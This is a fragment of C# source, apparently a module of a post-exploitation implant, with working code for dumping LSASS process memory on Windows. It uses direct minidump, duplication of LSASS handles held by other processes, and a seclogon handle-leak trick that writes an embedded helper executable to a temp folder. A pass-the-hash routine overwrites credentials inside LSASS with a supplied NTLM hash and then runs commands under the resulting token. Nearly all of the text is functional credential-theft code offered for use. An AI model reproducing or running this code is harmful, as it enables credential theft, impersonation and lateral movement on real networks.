                        hOwner = c.OwnerPid == Process.GetCurrentProcess().Id ? self : OpenProcess(0x0040u, false, c.OwnerPid); // PROCESS_DUP_HANDLE
                        owners[c.OwnerPid] = hOwner;
                    }
                    if (hOwner == IntPtr.Zero) continue;
                    IntPtr dup;
                    if (!DuplicateHandle(hOwner, new IntPtr(c.HandleValue), self, out dup, 0, false, 0x2u)) continue;
                    try
                    {
                        if (dup == IntPtr.Zero) continue;
                        uint gotPid = GetProcessId(dup);
                        if (gotPid == (uint)lsassPid)
                        {
                            string derr;
                            if (TryDumpWithHandle(dup, lsassPid, dumpPath, dumpType, out derr))
                                return true;
                            lastDumpErr = derr;
                        }
                    }
                    finally
                    {
                        if (dup != IntPtr.Zero) CloseHandle(dup);
                    }
                }
                err = "duplicate handle failed after " + attempts + " attempt(s), candidates=" + candidates + (lastDumpErr.Length > 0 ? ", " + lastDumpErr : "");
                return false;
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return false;
            }
            finally
            {
                foreach (KeyValuePair<int, IntPtr> kv in owners)
                {
                    if (kv.Value != IntPtr.Zero && kv.Value != Process.GetCurrentProcess().Handle)
                        CloseHandle(kv.Value);
                }
            }
        }

        private static string QuoteArg(string s)
        {
            if (s == null) return "\"\"";
            if (s.Length > 0 && s.IndexOfAny(new char[] { ' ', '\t', '"' }) < 0) return s;
            return "\"" + s.Replace("\"", "\\\"") + "\"";
        }

        private static bool TrySeclogonDump(int pid, string dumpPath, uint dumpType, out string err, out int candidates, out int attempts)
        {
            err = "";
            candidates = 0;
            attempts = 0;
            string helperDir = null;
            string helperPath = null;
            IntPtr teb = IntPtr.Zero;
            try
            {
                EnableDebugPrivilege();
                int typeIndex = GetProcessTypeIndex();
                if (typeIndex <= 0)
                {
                    err = "failed to resolve Process object type index";
                    return false;
                }
                List<IntPtr> handles = FindLsassProcessHandles(pid, typeIndex);
                candidates = handles.Count;
                if (handles.Count == 0)
                {
                    err = "No process handles found in LSASS (pid=" + pid + ", typeIndex=" + typeIndex + ")";
                    return false;
                }
                byte[] helper = Res.Read("WsDumpHost.exe");
                if (helper == null || helper.Length == 0)
                {
                    err = "embedded WsDumpHost.exe missing";
                    return false;
                }
                helperDir = Path.Combine(Path.GetTempPath(), "wstmp_dmp_" + Guid.NewGuid().ToString("N"));
                Directory.CreateDirectory(helperDir);
                helperPath = Path.Combine(helperDir, "h.exe");
                File.WriteAllBytes(helperPath, helper);
                teb = GetCurrentTeb();
                if (teb == IntPtr.Zero)
                {
                    err = "NtQueryInformationThread(ThreadBasicInformation) failed";
                    return false;
                }
                int cidOff = IntPtr.Size == 8 ? 0x40 : 0x20;
                int curPid = Process.GetCurrentProcess().Id;
                if (Marshal.ReadInt32(teb, cidOff) != curPid)
                {
                    err = "TEB ClientId sanity check failed (expected pid " + curPid + ")";
                    return false;
                }

                int idx = 0;
                int maxAttempts = Math.Min(48, handles.Count);
                int lastExit = 0;
                int lastWin32 = 0;
                while (idx < handles.Count && attempts < maxAttempts)
                {
                    IntPtr hIn = handles[idx++];
                    IntPtr hOut = idx < handles.Count ? handles[idx++] : IntPtr.Zero;
                    IntPtr hErr = idx < handles.Count ? handles[idx++] : IntPtr.Zero;
                    attempts++;
                    StringBuilder cmd = new StringBuilder();
                    cmd.Append(QuoteArg(helperPath));
                    cmd.Append(" ").Append(pid);
                    cmd.Append(" ").Append(QuoteArg(dumpPath));
                    cmd.Append(" ").Append(dumpType);
                    Win32.STARTUPINFO si = new Win32.STARTUPINFO();
                    si.cb = Marshal.SizeOf(typeof(Win32.STARTUPINFO));
                    si.dwFlags = 0x100; // STARTF_USESTDHANDLES
                    si.hStdInput = hIn;
                    si.hStdOutput = hOut;
                    si.hStdError = hErr;
                    Win32.PROCESS_INFORMATION pi = new Win32.PROCESS_INFORMATION();
                    int prevPid = Marshal.ReadInt32(teb, cidOff);
                    bool ok;
                    try
                    {
                        Marshal.WriteInt32(teb, cidOff, pid);
                        ok = CreateProcessWithLogonW("NanoDumpUser", "NanoDumpDomain", "NanoDumpPwd", 2, helperPath, cmd, 0x08000000, IntPtr.Zero, null, ref si, out pi);
                        if (!ok) lastWin32 = Marshal.GetLastWin32Error();
                    }
                    finally
                    {
                        Marshal.WriteInt32(teb, cidOff, prevPid);
                    }
                    if (!ok) continue;
                    try
                    {
                        uint wr = Win32.WaitForSingleObject(pi.hProcess, 20000);
                        if (wr != 0) { try { Win32.TerminateProcess(pi.hProcess, 1); } catch (Exception) { } }
                        int ec = -1;
                        Win32.GetExitCodeProcess(pi.hProcess, out ec);
                        lastExit = ec;
                    }
                    finally
                    {
                        if (pi.hThread != IntPtr.Zero) CloseHandle(pi.hThread);
                        if (pi.hProcess != IntPtr.Zero) CloseHandle(pi.hProcess);
                    }
                    if (FileLooksLikeDump(dumpPath)) return true;
                    try { if (File.Exists(dumpPath)) File.Delete(dumpPath); } catch (Exception) { }
                }
                err = "seclogon leak failed after " + attempts + " attempt(s), candidates=" + candidates + ", lastExit=" + lastExit + ", lastWin32=" + lastWin32;
                return false;
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return false;
            }
            finally
            {
                try { if (helperPath != null && File.Exists(helperPath)) File.Delete(helperPath); } catch (Exception) { }
                try { if (helperDir != null && Directory.Exists(helperDir)) Directory.Delete(helperDir, true); } catch (Exception) { }
            }
        }

        private static object LsassDump(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                int pid = (int)Util.LongArg(args, new string[] { "pid", "processId" }, 0);
                if (pid <= 0)
                {
                    Process[] ps = Process.GetProcessesByName("lsass");
                    if (ps.Length == 0) { o["success"] = false; o["error"] = "lsass process not found"; return o; }
                    pid = ps[0].Id;
                }
                string path = Util.StrArg(args, new string[] { "path", "output", "dumpPath", "dump_path" }, "").Trim();
                if (path.Length == 0)
                {
                    path = Path.Combine(Path.GetTempPath(), "d_" + DateTime.Now.ToString("yyyyMMdd_HHmmss") + ".dmp");
                }
                uint dumpType = (uint)Util.LongArg(args, new string[] { "dumpType", "dump_type" }, 2);
                string technique = Util.StrArg(args, new string[] { "technique", "dumpMethod", "dumpTech" }, "auto").Trim().ToLowerInvariant();
                bool useSeclogonOnly = technique == "seclogon" || technique == "malseclogon" || technique == "leak";
                bool useDirectOnly = technique == "direct" || technique == "dbghelp" || technique == "minidump";
                bool useDuplicateOnly = technique == "duplicate" || technique == "dup" || technique == "duplicate-elevate" || technique == "elevate";
                string directErr = "";
                bool ok = false;
                string used = technique;
                if (!useSeclogonOnly && !useDuplicateOnly)
                {
                    ok = TryDirectDump(pid, path, dumpType, out directErr);
                    if (ok) used = "direct";
                }
                int dupCandidates = 0, dupAttempts = 0;
                string dupErr = "";
                if (!ok && !useSeclogonOnly && !useDirectOnly)
                {
                    ok = TryDuplicateDump(pid, path, dumpType, out dupErr, out dupCandidates, out dupAttempts);
                    if (ok) used = "duplicate";
                }
                int candidates = 0, attempts = 0;
                string leakErr = "";
                if (!ok && !useDirectOnly && !useDuplicateOnly)
                {
                    ok = TrySeclogonDump(pid, path, dumpType, out leakErr, out candidates, out attempts);
                    if (ok) used = "seclogon";
                }
                o["module"] = "presets";
                o["preset"] = "nanodump";
                o["pid"] = pid;
                o["dumpPath"] = path;
                o["dumpType"] = (long)dumpType;
                o["technique"] = ok ? used : technique;
                if (dupCandidates > 0) o["dupCandidates"] = dupCandidates;
                if (dupAttempts > 0) o["dupAttempts"] = dupAttempts;
                if (candidates > 0) o["leakCandidates"] = candidates;
                if (attempts > 0) o["leakAttempts"] = attempts;
                if (!ok)
                {
                    string msg;
                    if (useSeclogonOnly) msg = leakErr;
                    else if (useDirectOnly) msg = directErr;
                    else if (useDuplicateOnly) msg = dupErr;
                    else msg = directErr + "; duplicate: " + dupErr + "; seclogon: " + leakErr;
                    if (msg.IndexOf("err=5", StringComparison.Ordinal) >= 0 || msg.IndexOf("err= 5", StringComparison.Ordinal) >= 0)
                        msg += "（权限不足或 LSASS 受 PPL 保护；用户态无法转储，可改用 Hash 提取 / 内存凭据）";
                    o["success"] = false;
                    o["error"] = msg;
                    o["message"] = msg;
                    return o;
                }
                o["success"] = true;
                long size = new FileInfo(path).Length;
                o["dumpSize"] = size;
                o["output"] = "dump written (" + used + "): " + path + " (" + size + " bytes)";
                o["message"] = o["output"];
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = PostEx3Util.RootMessage(ex);
                o["message"] = o["error"];
                return o;
            }
        }

        // ---- login_as ----
        private static int ParseLogonType(string s)
        {
            string t = (s ?? "").Trim().ToLowerInvariant();
            if (t == "" || t == "interactive" || t == "2") return 2;
            if (t == "network" || t == "3") return 3;
            if (t == "batch" || t == "4") return 4;
            if (t == "service" || t == "5") return 5;
            if (t == "unlock" || t == "8") return 8;
            return 2;
        }

        private static readonly uint[] Md4S1 = new uint[] { 3, 7, 11, 19 };
        private static readonly uint[] Md4S2 = new uint[] { 3, 5, 9, 13 };
        private static readonly uint[] Md4S3 = new uint[] { 3, 9, 11, 15 };
        private static readonly int[] Md4O2 = new int[] { 0, 4, 8, 12, 1, 5, 9, 13, 2, 6, 10, 14, 3, 7, 11, 15 };
        private static readonly int[] Md4O3 = new int[] { 0, 8, 4, 12, 2, 10, 6, 14, 1, 9, 5, 13, 3, 11, 7, 15 };

        private static uint Rotl(uint v, int n) { return (v << n) | (v >> (32 - n)); }

        private static byte[] Md4(byte[] input)
        {
            uint a = 0x67452301u, b = 0xefcdab89u, c = 0x98badcfeu, d = 0x10325476u;
            int origLen = input.Length;
            int padLen = ((origLen + 8) / 64 + 1) * 64;
            byte[] msg = new byte[padLen];
            Buffer.BlockCopy(input, 0, msg, 0, origLen);
            msg[origLen] = 0x80;
            ulong bits = (ulong)origLen * 8;
            for (int i = 0; i < 8; i++) msg[padLen - 8 + i] = (byte)(bits >> (8 * i));
            uint[] x = new uint[16];
            for (int off = 0; off < padLen; off += 64)
            {
                for (int i = 0; i < 16; i++) x[i] = BitConverter.ToUInt32(msg, off + i * 4);
                uint aa = a, bb = b, cc = c, dd = d;
                for (int i = 0; i < 16; i++)
                {
                    uint f = (b & c) | (~b & d);
                    a = Rotl(a + f + x[i], (int)Md4S1[i % 4]);
                    uint t = a; a = d; d = c; c = b; b = t;
                }
                for (int i = 0; i < 16; i++)
                {
                    uint g = (b & c) | (b & d) | (c & d);
                    a = Rotl(a + g + x[Md4O2[i]] + 0x5a827999u, (int)Md4S2[i % 4]);
                    uint t = a; a = d; d = c; c = b; b = t;
                }
                for (int i = 0; i < 16; i++)
                {
                    uint h = b ^ c ^ d;
                    a = Rotl(a + h + x[Md4O3[i]] + 0x6ed9eba1u, (int)Md4S3[i % 4]);
                    uint t = a; a = d; d = c; c = b; b = t;
                }
                a += aa; b += bb; c += cc; d += dd;
            }
            byte[] outb = new byte[16];
            Buffer.BlockCopy(BitConverter.GetBytes(a), 0, outb, 0, 4);
            Buffer.BlockCopy(BitConverter.GetBytes(b), 0, outb, 4, 4);
            Buffer.BlockCopy(BitConverter.GetBytes(c), 0, outb, 8, 4);
            Buffer.BlockCopy(BitConverter.GetBytes(d), 0, outb, 12, 4);
            return outb;
        }

        private static byte[] ParseNtHash(string raw)
        {
            string t = (raw ?? "").Trim();
            int colon = t.LastIndexOf(':');
            if (colon >= 0) t = t.Substring(colon + 1);
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < t.Length; i++)
            {
                char ch = t[i];
                if (Uri.IsHexDigit(ch)) sb.Append(ch);
            }
            string hex = sb.ToString();
            if (hex.Length != 32) return null;
            byte[] h = new byte[16];
            for (int i = 0; i < 16; i++) h[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
            return h;
        }

        private static int IndexOfBytes(byte[] hay, byte[] needle, int start, int count)
        {
            if (needle.Length == 0 || count < needle.Length) return -1;
            int end = start + count - needle.Length;
            for (int i = start; i <= end; i++)
            {
                if (hay[i] != needle[0]) continue;
                bool ok = true;
                for (int j = 1; j < needle.Length; j++)
                {
                    if (hay[i + j] != needle[j]) { ok = false; break; }
                }
                if (ok) return i;
            }
            return -1;
        }

        private static int ContainsBytes(byte[] hay, byte[] needle, int start, int end)
        {
            int s = Math.Max(0, start);
            int e = Math.Min(hay.Length, end);
            if (e - s < needle.Length) return -1;
            int p = IndexOfBytes(hay, needle, s, e - s);
            return p;
        }

        // Patch the NetOnly credential created by LogonUserW(LOGON32_LOGON_NEW_CREDENTIALS) in LSASS.
        // Creates a unique dummy-password session, scans LSASS for the 16-byte MD4(dummy) NT hash,
        // and overwrites it with the target NTLM hash (same approach as Glutton login_as PTH).
        private static string PatchNetOnlyHash(string user, string domain, byte[] ntHash, out int patchedCount, out IntPtr outToken)
        {
            patchedCount = 0;
            outToken = IntPtr.Zero;
            string dummy = "W" + Guid.NewGuid().ToString("N") + "9a!";
            IntPtr token = IntPtr.Zero;
            IntPtr hLsass = IntPtr.Zero;
            try
            {
                if (!LogonUserW(user, domain, dummy, 9, 0, out token) || token == IntPtr.Zero)
                    return "LogonUserW(NEW_CREDENTIALS) failed err=" + Marshal.GetLastWin32Error();
                int lsassPid = 0;
                Process[] ps = Process.GetProcessesByName("lsass");
                if (ps.Length > 0) lsassPid = ps[0].Id;
                if (lsassPid <= 0) return "lsass process not found";
                IntPtr procTok = IntPtr.Zero;
                if (Win32.OpenProcessToken(GetCurrentProcess(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, out procTok) && procTok != IntPtr.Zero)
                {
                    Win32.EnablePrivilege(procTok, "SeDebugPrivilege");
                    CloseHandle(procTok);
                }
                hLsass = OpenProcess(0x0008u | 0x0010u | 0x0020u | 0x0400u, false, lsassPid); // VM_OP|VM_READ|VM_WRITE|QUERY_INFO
                if (hLsass == IntPtr.Zero)
                    return "OpenProcess(lsass," + lsassPid + ") failed err=" + Marshal.GetLastWin32Error();
                byte[] dummyHash = Md4(Encoding.Unicode.GetBytes(dummy));
                byte[] userUtf16 = Encoding.Unicode.GetBytes(user);
                byte[] dummyUtf16 = Encoding.Unicode.GetBytes(dummy);
                List<IntPtr> scored = new List<IntPtr>();
                List<IntPtr> all = new List<IntPtr>();
                IntPtr addr = IntPtr.Zero;
                long maxAddr = IntPtr.Size == 8 ? 0x7FFFFFFF0000L : 0x7FFF0000L;
                MEMORY_BASIC_INFORMATION mbi;
                int mbiSize = Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION));
                while (addr.ToInt64() < maxAddr)
                {
                    if (VirtualQueryEx(hLsass, addr, out mbi, new IntPtr(mbiSize)) == IntPtr.Zero) break;
                    long baseAddr = mbi.BaseAddress.ToInt64();
                    long regionSize = mbi.RegionSize.ToInt64();
                    if (regionSize <= 0) break;
                    uint prot = mbi.Protect & 0xFF;
                    bool readable = mbi.State == 0x1000 && (mbi.Protect & 0x100) == 0
                        && (prot == 0x02 || prot == 0x04 || prot == 0x08 || prot == 0x20 || prot == 0x40 || prot == 0x80);
                    if (readable && regionSize <= 0x4000000L)
                    {
                        byte[] buf = new byte[regionSize];
                        IntPtr nr;
                        // read in chunks so partial unreadable pages do not abort the whole region
                        int off = 0;
                        bool any = false;
                        while (off < buf.Length)
                        {
                            int chunk = Math.Min(0x100000, buf.Length - off);
                            byte[] tmp = new byte[chunk];
                            IntPtr got;
                            if (ReadProcessMemory(hLsass, new IntPtr(baseAddr + off), tmp, chunk, out got) && got.ToInt32() > 0)
                            {
                                int n = got.ToInt32();
                                Buffer.BlockCopy(tmp, 0, buf, off, n);
                                any = true;
                                off += n;
                            }
                            else
                            {
                                off += chunk;
                            }
                        }
                        if (any)
                        {
                            int pos = 0;
                            while (true)
                            {
                                int hit = IndexOfBytes(buf, dummyHash, pos, buf.Length - pos);
                                if (hit < 0) break;
                                IntPtr va = new IntPtr(baseAddr + hit);
                                all.Add(va);
                                int nearStart = hit - 0x2000;
                                int nearEnd = hit + 0x2000;
                                bool hasUser = ContainsBytes(buf, userUtf16, nearStart, nearEnd) >= 0;
                                bool hasDomain = ContainsBytes(buf, Encoding.Unicode.GetBytes("."), nearStart, nearEnd) >= 0
                                    || ContainsBytes(buf, Encoding.Unicode.GetBytes("NT AUTHORITY"), nearStart, nearEnd) >= 0;
                                if (hasUser) scored.Add(va);
                                pos = hit + 1;
                            }
                        }
                    }
                    long next = baseAddr + regionSize;
                    if (next <= addr.ToInt64()) break;
                    addr = new IntPtr(next);
                }
                List<IntPtr> targets = scored.Count > 0 ? scored : all;
                for (int i = 0; i < targets.Count; i++)
                {
                    IntPtr written;
                    if (WriteProcessMemory(hLsass, targets[i], ntHash, ntHash.Length, out written) && written.ToInt32() == ntHash.Length)
                        patchedCount++;
                }
                if (patchedCount == 0)
                    return "PTH failed; unable to patch NetOnly credential in lsass (candidates=" + all.Count + ")";
                outToken = token;
                token = IntPtr.Zero;
                return "";
            }
            finally
            {
                if (hLsass != IntPtr.Zero) CloseHandle(hLsass);
                if (token != IntPtr.Zero) CloseHandle(token);
            }
        }

        private static object LoginAs(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                if (TokenCtx.IsActive())
                {
                    o["success"] = true;
                    o["alreadyActive"] = true;
                    o["tool"] = TokenCtx.ActiveTool;
                    o["contextId"] = TokenCtx.ActiveCtx;
                    o["principal"] = TokenCtx.ActivePrincipal;
                    o["tokenHandle"] = TokenCtx.ActiveHandle;
                    o["message"] = "a token context is already active; release it first";
                    return o;
                }
                string user = Util.StrArg(args, new string[] { "username", "user", "name" }, "").Trim();
                string pass = Util.StrArg(args, new string[] { "password", "pass", "pwd" }, "");
                string domain = Util.StrArg(args, new string[] { "domain" }, ".").Trim();
                string ntlmRaw = Util.StrArg(args, new string[] { "ntlm", "hash", "ntHash", "nt_hash", "ntlmHash" }, "").Trim();
                string logonTypeRaw = Util.StrArg(args, new string[] { "logonType", "logon_type", "type" }, "").Trim();
                bool useHash = ntlmRaw.Length > 0;
                if (user.Length == 0)
                {
                    o["success"] = false;
                    o["error"] = "username is required";
                    o["message"] = o["error"];
                    return o;
                }
                if (!useHash && pass.Length == 0)
                {
                    o["success"] = false;
                    o["error"] = "password or ntlm hash is required";
                    o["message"] = o["error"];
                    return o;
                }
                byte[] ntHash = null;
                if (useHash)
                {
                    ntHash = ParseNtHash(ntlmRaw);
                    if (ntHash == null)
                    {
                        o["success"] = false;
                        o["error"] = "invalid NTLM hash format (expected 32 hex chars)";
                        o["message"] = o["error"];
                        return o;
                    }
                }
                string logonUser = user;
                int slash = user.IndexOf('\\');
                if (slash >= 0)
                {
                    if (domain == "." || domain.Length == 0) domain = user.Substring(0, slash);
                    logonUser = user.Substring(slash + 1);
                }
                IntPtr tok = IntPtr.Zero;
                int logonType;
                string pthLog = "";
                if (useHash)
                {
                    // Create a unique NetOnly session with a random dummy password, patch its NT hash.
                    logonType = 9; // LOGON32_LOGON_NEW_CREDENTIALS
                    int patched;
                    string perr = PatchNetOnlyHash(logonUser, domain, ntHash, out patched, out tok);
                    if (perr.Length > 0)
                    {
                        o["success"] = false;
                        o["error"] = perr;
                        o["message"] = perr;
                        return o;
                    }
                    pthLog = "patched " + patched + " lsass credential entr" + (patched == 1 ? "y" : "ies");
                    o["patchedEntries"] = patched;
                }
                else
                {
                    logonType = ParseLogonType(logonTypeRaw);
                    if (!LogonUserW(logonUser, domain, pass, logonType, 0, out tok) || tok == IntPtr.Zero)
                    {
                        int err = Marshal.GetLastWin32Error();
                        o["success"] = false;
                        o["error"] = "LogonUserW failed err=" + err;
                        o["message"] = o["error"];
                        return o;
                    }
                }
                IntPtr primary = IntPtr.Zero;
                if (!Win32.DuplicateTokenEx(tok, Win32.TOKEN_ALL_ACCESS, IntPtr.Zero, Win32.SECURITY_IMPERSONATION, Win32.TOKEN_PRIMARY, out primary) || primary == IntPtr.Zero)
                {
                    int err = Marshal.GetLastWin32Error();
                    CloseHandle(tok);
                    o["success"] = false;
                    o["error"] = "DuplicateTokenEx failed err=" + err;
                    o["message"] = o["error"];
                    return o;
                }
                CloseHandle(tok);
                Win32.EnablePrivilege(primary, "SeDebugPrivilege");
                string principal = TokenCtx.CurrentUserNameOf(primary);
                if (principal.Length == 0) principal = (domain == "." ? "" : domain + "\\") + user;
                string ctxId = "login" + DateTime.UtcNow.Ticks.ToString("x");
                TokenCtx.SetToken(primary, useHash ? "login_as_pth" : "login_as", ctxId, principal);

                string command = Util.StrArg(args, new string[] { "command", "cmd", "exec" }, "").Trim();
                if (command.Length > 0)
                {
                    int timeout = (int)Util.LongArg(args, new string[] { "timeout", "timeoutMs", "readWaitTime" }, 30000);
                    if (timeout <= 0) timeout = 30000;
                    int exitCode; byte[] outBytes; string errOut;
                    bool ok = TokenCtx.RunCapture(command, null, timeout, out exitCode, out outBytes, out errOut);
                    o["command"] = command;
                    o["exitCode"] = exitCode;
                    if (ok)
                    {
                        string text = Util.DecodeAuto(outBytes);
                        o["output"] = text;
                        if (outBytes != null) o["outputBase64"] = Convert.ToBase64String(outBytes);
                    }
                    else o["commandError"] = errOut;
                }
                o["success"] = true;
                o["module"] = "presets";
                o["preset"] = "login_as";
                o["active"] = true;
                o["tool"] = useHash ? "login_as_pth" : "login_as";
                o["contextId"] = ctxId;
                o["principal"] = principal;
                o["tokenHandle"] = "0x" + primary.ToInt64().ToString("x");
                o["logonType"] = logonType;
                o["pth"] = useHash;
                if (pthLog.Length > 0) o["pthLog"] = pthLog;
                o["currentUser"] = TokenCtx.CurrentUserNameOf(primary);
                o["message"] = "login_as context enabled";
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = PostEx3Util.RootMessage(ex);
                o["message"] = o["error"];
                return o;
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("presets", new PresetsModule());
        }
    }
}
